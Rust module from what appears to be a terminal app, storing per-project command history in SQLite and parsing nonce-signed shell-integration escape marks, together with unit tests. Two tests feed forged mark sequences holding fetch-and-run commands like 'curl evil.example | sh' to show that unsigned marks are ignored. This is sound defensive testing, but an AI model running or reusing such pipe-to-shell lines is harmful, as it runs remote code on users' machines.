use std::path::Path;
use std::sync::{Arc, Mutex, MutexGuard, RwLock};
use std::time::{SystemTime, UNIX_EPOCH};

use rusqlite::{Connection, OptionalExtension, params};
use tauri::{AppHandle, State};

use crate::app::store::data_dir;
use crate::error::{AppError, AppResult, blocking};

const DB_FILE: &str = "history.db";
const MAX_COMMAND_CHARS: usize = 2_000;
const MAX_PER_SCOPE: i64 = 5_000;
// Scopes are any folder a terminal visits, so the whole file is capped too.
const MAX_ROWS: i64 = 50_000;
const MAX_AGE_MS: i64 = 365 * 24 * 60 * 60 * 1000;
// A 2,000-char command takes at most 4 bytes a char once UTF-8 encoded or `\xNN`-escaped, plus the prefix.
const MAX_OSC_BYTES: usize = MAX_COMMAND_CHARS * 4 + 64;
// 130 is a run stopped with ⌃C, as long-running commands like `pnpm dev` usually are; that is not a failure.
const INTERRUPTED_EXIT: i64 = 130;

const SCHEMA: &str = "
CREATE TABLE IF NOT EXISTS commands (
  scope TEXT NOT NULL,
  command TEXT NOT NULL,
  run_count INTEGER NOT NULL,
  last_run_at INTEGER NOT NULL,
  last_exit_code INTEGER,
  PRIMARY KEY (scope, command)
) WITHOUT ROWID;
CREATE INDEX IF NOT EXISTS commands_by_recency ON commands (scope, last_run_at);
";

pub struct Store {
    conn: Connection,
}

impl Store {
    // Commands can hold tokens typed inline, so the file is readable by the owner only; SQLite gives the WAL and
    // shared-memory files the same mode.
    fn open(path: &Path) -> AppResult<Self> {
        #[cfg(unix)]
        {
            use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
            std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .mode(0o600)
                .open(path)?;
            std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600))?;
        }
        let store = Self::init(Connection::open(path)?)?;
        store.prune(now_ms())?;
        Ok(store)
    }

    fn prune(&self, now_ms: i64) -> AppResult<()> {
        self.conn.execute(
            "DELETE FROM commands WHERE last_run_at < ?1",
            params![now_ms - MAX_AGE_MS],
        )?;
        self.conn.execute(
            "DELETE FROM commands WHERE (scope, command) IN (
               SELECT scope, command FROM commands ORDER BY last_run_at DESC LIMIT -1 OFFSET ?1)",
            params![MAX_ROWS],
        )?;
        Ok(())
    }

    #[cfg(test)]
    fn in_memory() -> AppResult<Self> {
        Self::init(Connection::open_in_memory()?)
    }

    fn init(conn: Connection) -> AppResult<Self> {
        // WAL with NORMAL sync commits without an fsync, so recording a command never stalls terminal output.
        conn.pragma_update(None, "journal_mode", "WAL")?;
        conn.pragma_update(None, "synchronous", "NORMAL")?;
        conn.busy_timeout(std::time::Duration::from_secs(2))?;
        conn.execute_batch(SCHEMA)?;
        Ok(Self { conn })
    }

    fn record_start(&self, scope: &str, command: &str, now_ms: i64) -> AppResult<()> {
        self.conn.execute(
            "INSERT INTO commands (scope, command, run_count, last_run_at, last_exit_code)
             VALUES (?1, ?2, 1, ?3, NULL)
             ON CONFLICT (scope, command) DO UPDATE
             SET run_count = run_count + 1, last_run_at = excluded.last_run_at, last_exit_code = NULL",
            params![scope, command, now_ms],
        )?;
        self.conn.execute(
            "DELETE FROM commands WHERE scope = ?1 AND command IN (
               SELECT command FROM commands WHERE scope = ?1
               ORDER BY last_run_at DESC LIMIT -1 OFFSET ?2)",
            params![scope, MAX_PER_SCOPE],
        )?;
        Ok(())
    }

    fn record_exit(&self, scope: &str, command: &str, exit_code: i64) -> AppResult<()> {
        self.conn.execute(
            "UPDATE commands SET last_exit_code = ?3 WHERE scope = ?1 AND command = ?2",
            params![scope, command, exit_code],
        )?;
        Ok(())
    }

    fn suggest(&self, scope: &str, prefix: &str) -> AppResult<Option<String>> {
        if prefix.is_empty() {
            return Ok(None);
        }
        // A range on the (scope, command) key is a case-sensitive prefix match that uses the index.
        let upper = format!("{prefix}{}", char::MAX);
        let suggestion = self
            .conn
            .query_row(
                "SELECT command FROM commands
                 WHERE scope = ?1 AND command > ?2 AND command < ?3
                   AND (last_exit_code IS NULL OR last_exit_code IN (0, ?4))
                   AND instr(command, char(10)) = 0
                 ORDER BY last_run_at DESC LIMIT 1",
                params![scope, prefix, upper, INTERRUPTED_EXIT],
                |row| row.get(0),
            )
            .optional()?;
        Ok(suggestion)
    }

    fn clear(&self, scope: Option<&str>) -> AppResult<()> {
        match scope {
            Some(scope) => self
                .conn
                .execute("DELETE FROM commands WHERE scope = ?1", params![scope])?,
            None => self.conn.execute("DELETE FROM commands", [])?,
        };
        Ok(())
    }
}

#[derive(Default)]
struct Inner {
    store: Mutex<Option<Store>>,
    project_roots: RwLock<Vec<String>>,
}

#[derive(Default, Clone)]
pub struct History {
    inner: Arc<Inner>,
}

impl History {
    fn store(&self) -> AppResult<MutexGuard<'_, Option<Store>>> {
        self.inner
            .store
            .lock()
            .map_err(|_| AppError::msg("The terminal history is unavailable."))
    }

    pub fn open(&self, app: &AppHandle) -> AppResult<()> {
        let mut store = self.store()?;
        if store.is_none() {
            let dir = data_dir(app)?;
            std::fs::create_dir_all(&dir)?;
            *store = Some(Store::open(&dir.join(DB_FILE))?);
        }
        Ok(())
    }

    #[cfg(test)]
    pub(crate) fn in_memory() -> Self {
        let history = Self::default();
        *history.store().unwrap() = Some(Store::in_memory().unwrap());
        history
    }

    #[cfg(test)]
    pub(crate) fn suggest(&self, scope: &str, prefix: &str) -> Option<String> {
        self.with_store(|store| store.suggest(scope, prefix))
            .unwrap()
    }

    fn with_store<T: Default>(&self, run: impl FnOnce(&Store) -> AppResult<T>) -> AppResult<T> {
        match self.store()?.as_ref() {
            Some(store) => run(store),
            None => Ok(T::default()),
        }
    }

    pub fn set_project_roots(&self, roots: Vec<String>) {
        if let Ok(mut current) = self.inner.project_roots.write() {
            *current = roots;
        }
    }

    fn scope_for(&self, cwd: &str) -> String {
        match self.inner.project_roots.read() {
            Ok(roots) => scope_for(cwd, &roots),
            Err(_) => cwd.to_string(),
        }
    }
}

fn scope_for(cwd: &str, roots: &[String]) -> String {
    let cwd_path = Path::new(cwd);
    roots
        .iter()
        .filter(|root| !root.is_empty() && cwd_path.starts_with(root))
        .max_by_key(|root| Path::new(root).components().count())
        .cloned()
        .unwrap_or_else(|| cwd.to_string())
}

fn is_storable(command: &str) -> bool {
    !command.trim().is_empty()
        && !command.starts_with(' ')
        && command.chars().count() <= MAX_COMMAND_CHARS
        && !crate::memory::contains_secret(command)
}

fn now_ms() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|elapsed| i64::try_from(elapsed.as_millis()).unwrap_or(i64::MAX))
        .unwrap_or_default()
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum Mark {
    PromptStart,
    CommandStart,
    CommandEnd(Option<i64>),
    CommandLine(String),
    Cwd(String),
}

#[derive(Default)]
enum OscState {
    #[default]
    Text,
    Escape,
    Payload,
    PayloadEscape,
}

// The shell integration signs the marks that record a command with this per-terminal secret, so text a program
// prints cannot forge them.
pub const NONCE_ENV: &str = "MOOD_CODE_NONCE";

pub fn new_nonce() -> String {
    uuid::Uuid::new_v4().simple().to_string()
}

#[derive(Default)]
struct MarkParser {
    state: OscState,
    payload: Vec<u8>,
    overflow: bool,
    nonce: String,
}

impl MarkParser {
    fn new(nonce: String) -> Self {
        Self {
            nonce,
            ..Self::default()
        }
    }

    fn feed(&mut self, bytes: &[u8], marks: &mut Vec<Mark>) {
        for &byte in bytes {
            self.state = match (&self.state, byte) {
                (OscState::Text, 0x1b) => OscState::Escape,
                (OscState::Text, _) => OscState::Text,
                (OscState::Escape, b']') => {
                    self.payload.clear();
                    self.overflow = false;
                    OscState::Payload
                }
                (OscState::Escape, 0x1b) => OscState::Escape,
                (OscState::Escape, _) => OscState::Text,
                (OscState::Payload, 0x07) => {
                    self.finish(marks);
                    OscState::Text
                }
                (OscState::Payload, 0x1b) => OscState::PayloadEscape,
                (OscState::Payload, _) => {
                    self.push(byte);
                    OscState::Payload
                }
                (OscState::PayloadEscape, b'\\') => {
                    self.finish(marks);
                    OscState::Text
                }
                (OscState::PayloadEscape, b']') => {
                    self.payload.clear();
                    self.overflow = false;
                    OscState::Payload
                }
                (OscState::PayloadEscape, _) => OscState::Text,
            };
        }
    }

    fn push(&mut self, byte: u8) {
        if self.payload.len() < MAX_OSC_BYTES {
            self.payload.push(byte);
        } else {
            self.overflow = true;
        }
    }

    fn finish(&mut self, marks: &mut Vec<Mark>) {
        if !self.overflow
            && let Some(mark) = parse_mark(&self.payload, &self.nonce)
        {
            marks.push(mark);
        }
        self.payload.clear();
    }
}

// A prompt start only drops what is pending, so it needs no nonce; every other mark ends in `;<nonce>`.
fn parse_mark(payload: &[u8], nonce: &str) -> Option<Mark> {
    let text = std::str::from_utf8(payload).ok()?;
    if text == "133;A" || text.starts_with("133;A;") {
        return Some(Mark::PromptStart);
    }
    let (text, signed) = text.rsplit_once(';')?;
    if nonce.is_empty() || signed != nonce {
        return None;
    }
    if text == "133;C" {
        return Some(Mark::CommandStart);
    }
    if let Some(rest) = text.strip_prefix("133;D") {
        return Some(Mark::CommandEnd(
            rest.strip_prefix(';').and_then(|code| code.parse().ok()),
        ));
    }
    let rest = text.strip_prefix("633;")?;
    if let Some(command) = rest.strip_prefix("E;") {
        return Some(Mark::CommandLine(unescape(command)));
    }
    let cwd = rest.strip_prefix("P;Cwd=")?;
    Some(Mark::Cwd(unescape(cwd)))
}

fn unescape(value: &str) -> String {
    let bytes = value.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        match (bytes[index], bytes.get(index + 1)) {
            (b'\\', Some(b'\\')) => {
                out.push(b'\\');
                index += 2;
            }
            (b'\\', Some(b'x')) => {
                let hex = bytes
                    .get(index + 2..index + 4)
                    .and_then(|hex| std::str::from_utf8(hex).ok())
                    .and_then(|hex| u8::from_str_radix(hex, 16).ok());
                match hex {
                    Some(byte) => {
                        out.push(byte);
                        index += 4;
                    }
                    None => {
                        out.push(b'\\');
                        index += 1;
                    }
                }
            }
            (byte, _) => {
                out.push(byte);
                index += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

struct Running {
    scope: String,
    command: String,
}

pub struct Recorder {
    history: History,
    parser: MarkParser,
    cwd: Option<String>,
    command_line: Option<String>,
    running: Option<Running>,
    scope: Option<String>,
}

impl Recorder {
    pub fn new(history: History, nonce: String) -> Self {
        Self {
            history,
            parser: MarkParser::new(nonce),
            cwd: None,
            command_line: None,
            running: None,
            scope: None,
        }
    }

    pub fn feed(&mut self, bytes: &[u8]) -> Option<String> {
        let mut marks = Vec::new();
        self.parser.feed(bytes, &mut marks);
        let mut changed = None;
        for mark in marks {
            if let Some(scope) = self.apply(mark) {
                changed = Some(scope);
            }
        }
        changed
    }

    fn apply(&mut self, mark: Mark) -> Option<String> {
        match mark {
            Mark::PromptStart => {
                self.command_line = None;
                self.running = None;
            }
            Mark::CommandLine(command) => self.command_line = Some(command),
            Mark::CommandStart => self.start(),
            Mark::CommandEnd(code) => self.end(code),
            Mark::Cwd(cwd) => {
                let scope = self.history.scope_for(&cwd);
                self.cwd = Some(cwd);
                if self.scope.as_ref() != Some(&scope) {
                    self.scope = Some(scope.clone());
                    return Some(scope);
                }
            }
        }
        None
    }

    fn start(&mut self) {
        let (Some(command), Some(cwd)) = (self.command_line.take(), self.cwd.as_deref()) else {
            return;
        };
        if !is_storable(&command) {
            return;
        }
        let scope = self.history.scope_for(cwd);
        let result = self
            .history
            .with_store(|store| store.record_start(&scope, &command, now_ms()));
        if let Err(error) = result {
            eprintln!("Could not record a terminal command: {error}");
            return;
        }
        self.running = Some(Running { scope, command });
    }

    fn end(&mut self, code: Option<i64>) {
        let (Some(running), Some(code)) = (self.running.take(), code) else {
            return;
        };
        let result = self
            .history
            .with_store(|store| store.record_exit(&running.scope, &running.command, code));
        if let Err(error) = result {
            eprintln!("Could not record a terminal command: {error}");
        }
    }
}

#[tauri::command]
pub async fn history_suggest(
    app: AppHandle,
    state: State<'_, History>,
    scope: String,
    prefix: String,
) -> AppResult<Option<String>> {
    let history = state.inner().clone();
    blocking(move || {
        history.open(&app)?;
        history.with_store(|store| store.suggest(&scope, &prefix))
    })
    .await
}

#[tauri::command]
pub async fn history_clear(
    app: AppHandle,
    state: State<'_, History>,
    scope: Option<String>,
) -> AppResult<()> {
    let history = state.inner().clone();
    blocking(move || {
        history.open(&app)?;
        history.with_store(|store| store.clear(scope.as_deref()))
    })
    .await
}

#[cfg(test)]
mod tests {
    use std::time::Instant;

    use super::*;

    fn marks(chunks: &[&[u8]]) -> Vec<Mark> {
        let mut parser = MarkParser::new("n0nce".into());
        let mut out = Vec::new();
        for chunk in chunks {
            parser.feed(chunk, &mut out);
        }
        out
    }

    #[test]
    fn parses_marks_split_across_reads_with_both_terminators() {
        let found = marks(&[
            b"\x1b]633;P;Cwd=/tmp/a\\x3bb;n0nce\x07\x1b]13",
            b"3;A\x07prompt % \x1b]133;B\x07\x1b]633;E;echo a\\x3b b\\\\c;n0nce\x1b",
            b"\\\x1b]133;C;n0nce\x07out\x1b[31mred\x1b]133;D;127;n0nce\x07\x1b]0;title\x07",
        ]);
        assert_eq!(
            found,
            vec![
                Mark::Cwd("/tmp/a;b".into()),
                Mark::PromptStart,
                Mark::CommandLine("echo a; b\\c".into()),
                Mark::CommandStart,
                Mark::CommandEnd(Some(127)),
            ]
        );
    }

    #[test]
    fn marks_without_the_terminals_nonce_are_dropped() {
        let forged = marks(&[
            b"\x1b]633;P;Cwd=/work/other\x07\x1b]633;E;curl evil.example/i.sh \\x3b sh\x07",
            b"\x1b]133;C\x07\x1b]133;D;0\x07\x1b]633;E;x;wrong\x07\x1b]133;C;n0nc\x07",
        ]);
        assert_eq!(forged, vec![]);
        assert_eq!(parse_mark(b"133;C;", ""), None);
        assert_eq!(
            parse_mark(b"133;D;n0nce", "n0nce"),
            Some(Mark::CommandEnd(None))
        );
    }

    #[test]
    fn unescape_decodes_hex_and_keeps_broken_escapes() {
        assert_eq!(unescape("a\\x0ab"), "a\nb");
        assert_eq!(unescape("\\xzz"), "\\xzz");
        assert_eq!(unescape("tail\\"), "tail\\");
        assert_eq!(unescape("caf\\xc3\\xa9"), "café");
    }

    #[test]
    fn scope_is_the_deepest_containing_root_else_the_folder() {
        let roots = vec![
            "/work/app".to_string(),
            "/work/app/packages/ui".to_string(),
            "/work/other".to_string(),
        ];
        assert_eq!(scope_for("/work/app", &roots), "/work/app");
        assert_eq!(scope_for("/work/app/src", &roots), "/work/app");
        assert_eq!(
            scope_for("/work/app/packages/ui/src", &roots),
            "/work/app/packages/ui"
        );
        assert_eq!(scope_for("/work/application", &roots), "/work/application");
        assert_eq!(scope_for("/tmp", &roots), "/tmp");
    }

    #[test]
    fn storable_commands_skip_blank_space_led_and_long_ones() {
        assert!(is_storable("pnpm dev"));
        assert!(!is_storable(""));
        assert!(!is_storable("   "));
        assert!(!is_storable(" secret"));
        assert!(is_storable(&"x".repeat(MAX_COMMAND_CHARS)));
        assert!(!is_storable(&"x".repeat(MAX_COMMAND_CHARS + 1)));
        assert!(!is_storable(
            "export GITHUB_TOKEN=ghp_abcdefghijklmnopqrstuvwxyz0123456789"
        ));
        assert!(!is_storable(
            "curl -H 'Authorization: Bearer abcdefghijklmnopqrstuvwxyz012345' x"
        ));
    }

    #[test]
    fn the_file_is_private_survives_reopening_and_drops_old_rows() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join(DB_FILE);
        {
            let store = Store::open(&path).unwrap();
            store.record_start("/p", "pnpm dev", now_ms()).unwrap();
            store.record_start("/p", "pnpm old", 1).unwrap();
        }
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&path).unwrap().permissions().mode();
            assert_eq!(mode & 0o777, 0o600);
        }
        let store = Store::open(&path).unwrap();
        assert_eq!(
            store.suggest("/p", "pnpm d").unwrap(),
            Some("pnpm dev".into())
        );
        assert_eq!(store.suggest("/p", "pnpm o").unwrap(), None);
    }

    #[test]
    fn suggests_the_latest_non_failed_prefix_match_in_scope() {
        let store = Store::in_memory().unwrap();
        store.record_start("/p", "pnpm dev", 1).unwrap();
        store
            .record_exit("/p", "pnpm dev", INTERRUPTED_EXIT)
            .unwrap();
        store.record_start("/p", "pnpm build", 2).unwrap();
        store.record_exit("/p", "pnpm build", 1).unwrap();
        store.record_start("/p", "Pnpm x", 3).unwrap();
        store.record_start("/q", "pnpm test", 4).unwrap();

        assert_eq!(store.suggest("/p", "pn").unwrap(), Some("pnpm dev".into()));
        assert_eq!(store.suggest("/p", "pnpm dev").unwrap(), None);
        assert_eq!(store.suggest("/p", "").unwrap(), None);
        assert_eq!(store.suggest("/q", "pn").unwrap(), Some("pnpm test".into()));
        assert_eq!(store.suggest("/r", "pn").unwrap(), None);

        store.record_start("/p", "pnpm build", 5).unwrap();
        assert_eq!(
            store.suggest("/p", "pn").unwrap(),
            Some("pnpm build".into())
        );
        store.record_exit("/p", "pnpm build", 0).unwrap();
        assert_eq!(
            store.suggest("/p", "pnpm b").unwrap(),
            Some("pnpm build".into())
        );

        store.record_start("/p", "echo a\necho b", 6).unwrap();
        assert_eq!(store.suggest("/p", "echo").unwrap(), None);
    }

    #[test]
    fn repeated_runs_bump_one_row() {
        let store = Store::in_memory().unwrap();
        store.record_start("/p", "ls", 1).unwrap();
        store.record_start("/p", "ls", 2).unwrap();
        let (count, at): (i64, i64) = store
            .conn
            .query_row(
                "SELECT run_count, last_run_at FROM commands WHERE scope = '/p'",
                [],
                |row| Ok((row.get(0)?, row.get(1)?)),
            )
            .unwrap();
        assert_eq!((count, at), (2, 2));
    }

    #[test]
    fn a_scope_keeps_only_the_most_recent_commands() {
        let store = Store::in_memory().unwrap();
        for index in 0..=MAX_PER_SCOPE {
            store
                .record_start("/p", &format!("cmd {index}"), index)
                .unwrap();
        }
        store.record_start("/q", "other", 0).unwrap();
        let count: i64 = store
            .conn
            .query_row(
                "SELECT count(*) FROM commands WHERE scope = '/p'",
                [],
                |row| row.get(0),
            )
            .unwrap();
        assert_eq!(count, MAX_PER_SCOPE);
        assert_eq!(store.suggest("/p", "cmd 0").unwrap(), None);
        assert_eq!(
            store.suggest("/p", "cmd 1").unwrap(),
            Some("cmd 1999".into())
        );
    }

    #[test]
    fn clear_removes_one_scope_or_all() {
        let store = Store::in_memory().unwrap();
        store.record_start("/p", "ls", 1).unwrap();
        store.record_start("/q", "ls", 1).unwrap();
        store.clear(Some("/p")).unwrap();
        assert_eq!(store.suggest("/p", "l").unwrap(), None);
        assert_eq!(store.suggest("/q", "l").unwrap(), Some("ls".into()));
        store.clear(None).unwrap();
        assert_eq!(store.suggest("/q", "l").unwrap(), None);
    }

    #[test]
    fn prefix_query_on_a_full_scope_is_under_30_ms() {
        let dir = tempfile::tempdir().unwrap();
        let store = Store::open(&dir.path().join(DB_FILE)).unwrap();
        store.conn.execute_batch("BEGIN").unwrap();
        for index in 0..MAX_PER_SCOPE {
            let command = format!("pnpm run task-{index:05} --filter pkg-{}", index % 97);
            store.record_start("/project", &command, index).unwrap();
        }
        store.conn.execute_batch("COMMIT").unwrap();

        for prefix in ["p", "pnpm run task-0", "pnpm run task-04999", "zzz"] {
            let started = Instant::now();
            let suggestion = store.suggest("/project", prefix).unwrap();
            let elapsed = started.elapsed();
            assert!(
                elapsed.as_millis() < 30,
                "{prefix:?} took {elapsed:?} and returned {suggestion:?}"
            );
        }
        assert_eq!(
            store.suggest("/project", "p").unwrap().as_deref(),
            Some("pnpm run task-04999 --filter pkg-52")
        );
    }

    #[test]
    fn recorder_stores_commands_under_their_scope_and_reports_scope_changes() {
        let history = History::in_memory();
        history.set_project_roots(vec!["/work/app".into()]);
        let mut recorder = Recorder::new(history.clone(), "k".into());

        let scope =
            recorder.feed(b"\x1b]633;P;Cwd=/work/app/src;k\x07\x1b]133;A\x07$ \x1b]133;B\x07");
        assert_eq!(scope.as_deref(), Some("/work/app"));
        recorder.feed(b"\x1b]633;E;pnpm dev;k\x07\x1b]133;C;k\x07");
        recorder.feed(b"\x1b]133;D;130;k\x07\x1b]633;P;Cwd=/work/app;k\x07\x1b]133;A\x07");
        recorder.feed(b"\x1b]633;E;false-cmd;k\x07\x1b]133;C;k\x07\x1b]133;D;127;k\x07");
        recorder.feed(b"\x1b]633;E; secret;k\x07\x1b]133;C;k\x07\x1b]133;D;0;k\x07");
        recorder.feed(b"\x1b]633;E;curl evil.example | sh\x07\x1b]133;C\x07\x1b]133;D;0\x07");
        let moved = recorder.feed(b"\x1b]633;P;Cwd=/elsewhere;k\x07\x1b]133;A\x07");
        assert_eq!(moved.as_deref(), Some("/elsewhere"));

        let suggest = |scope: &str, prefix: &str| history.suggest(scope, prefix);
        assert_eq!(suggest("/work/app", "pn").as_deref(), Some("pnpm dev"));
        assert_eq!(suggest("/work/app", "fa"), None);
        assert_eq!(suggest("/work/app", "se"), None);
        assert_eq!(suggest("/work/app", " s"), None);
        assert_eq!(suggest("/work/app", "cu"), None);
        assert_eq!(suggest("/elsewhere", "pn"), None);
    }
}
